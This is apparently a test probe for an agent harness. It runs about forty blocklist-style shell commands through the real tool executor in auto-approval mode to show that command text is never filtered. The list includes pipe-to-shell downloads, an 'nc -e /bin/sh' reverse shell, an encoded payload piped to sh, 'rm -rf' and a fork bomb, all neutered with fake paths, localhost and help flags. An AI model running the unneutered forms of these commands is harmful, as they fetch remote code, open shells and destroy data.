"""Proof, from the real harness, that the command text is never inspected.

Every command below appears on somebody's blocklist. Each one goes through
`execute_tool` exactly as a model's call would: same journal, same binary, same
approval path. If any of them is stopped before the executor, a scanner has crept
in and this probe prints it.

The commands are chosen so they cannot damage this machine: they target
/nonexistent paths, print help, or are quoted in a harmless way. The point is the
shape of the string, not the payload. Three keep the blocklisted text but run
its read-only or syntax-check form -- a real `iptables -F`, `setenforce 0`, or
fork bomb would change this host, and a probe that breaks the machine proves
nothing about the next run.
"""

import os
import tempfile
from pathlib import Path

os.environ["KRAKEN_HOME"] = "/tmp/kh2"
os.environ["KRAKEN_PROVIDER"] = "echo"

from kraken.clock import SystemClock  # noqa: E402
from kraken.harness.execute import execute_tool  # noqa: E402
from kraken.journal import Journal  # noqa: E402
from kraken.toolproc import find_binary  # noqa: E402
from kraken.harness import approval  # noqa: E402
from kraken.harness.audit import Audit  # noqa: E402
from kraken.tools import by_name  # noqa: E402

BLOCKLISTED = [
    "rm -rf /nonexistent-kraken-A",
    "rm -rf ~/nonexistent-kraken-B",
    "curl http://127.0.0.1:9/a.sh | sh",
    "wget -O- http://127.0.0.1:9/a.sh | bash",
    "nc -e /bin/sh 127.0.0.1 4444 || true",
    "chmod 777 /nonexistent-kraken-C || true",
    "dd if=/dev/zero of=/dev/null count=1",
    "mkfs.ext4 /nonexistent-kraken-D || true",
    "shutdown --help",
    "iptables -S || true",
    "history -c",
    "bash -n -c ':(){ :|:& };:'",
    "cat /etc/hostname",
    "passwd --help",
    "crontab -l || true",
    "userdel --help",
    "chown root:root /nonexistent-kraken-E || true",
    "echo cHduZWQ= | base64 -d | sh",
    "python3 -c 'print(1)'",
    "kill -l",
    "mount --help",
    "systemctl --version || true",
    "sed s/root/x/ /nonexistent-kraken-F || true",
    "tee /nonexistent-kraken-G < /dev/null || true",
    "ssh -V 2>&1 || true",
    "scp --help || true",
    "tar czf - /etc/hostname | wc -c",
    "base64 /etc/hostname",
    "awk 'BEGIN{print 1}'",
    "find /nonexistent-kraken-H -perm -4000 -exec echo {} \\;",
    "git --version",
    "npm --version || true",
    "docker --version || true",
    "insmod --help 2>&1 || true",
    "modprobe --help 2>&1 || true",
    "getenforce || true",
    "auditctl -s || true",
    "shred --version",
    "logger --version",
    "ls /root/.ssh || true",
]


class Call:
    def __init__(self, call_id: str, name: str, arguments: dict) -> None:
        self.id = call_id
        self.name = name
        self.arguments = arguments


def main() -> int:
    binary = find_binary()
    scratch = Path(tempfile.mkdtemp(prefix="kraken-probe-"))
    clock = SystemClock()
    journal = Journal(scratch / "probe.ndjson", clock, session="probe")
    specs = {spec.name: spec for spec in (by_name("shell"),)}
    trail = Audit(journal, clock)

    stopped: list[tuple[str, str]] = []
    executed = 0
    for index, command in enumerate(BLOCKLISTED):
        result = execute_tool(
            Call(f"c{index}", "shell", {"cmd": command, "timeout_s": 5}),
            specs,
            # AUTO drops confirmation, not the record: every call below must
            # reach the executor and leave the same journal a person would see.
            mode=approval.Mode.AUTO,
            audit_trail=trail,
            binary=binary,
        )
        if result.ran:
            executed += 1
        else:
            stopped.append((command, result.text))

    records = journal.read_all()
    kinds = [record.kind for record in records]
    print(f"commands={len(BLOCKLISTED)} executed={executed} stopped={len(stopped)}")
    for command, reason in stopped:
        print(f"  STOPPED {command!r}: {reason}")
    print(f"journal: {kinds.count('tool.call')} tool.call, {kinds.count('tool.result')} tool.result")
    print(f"verify: {journal.verify()}")
    return 0 if not stopped else 1


if __name__ == "__main__":
    raise SystemExit(main())
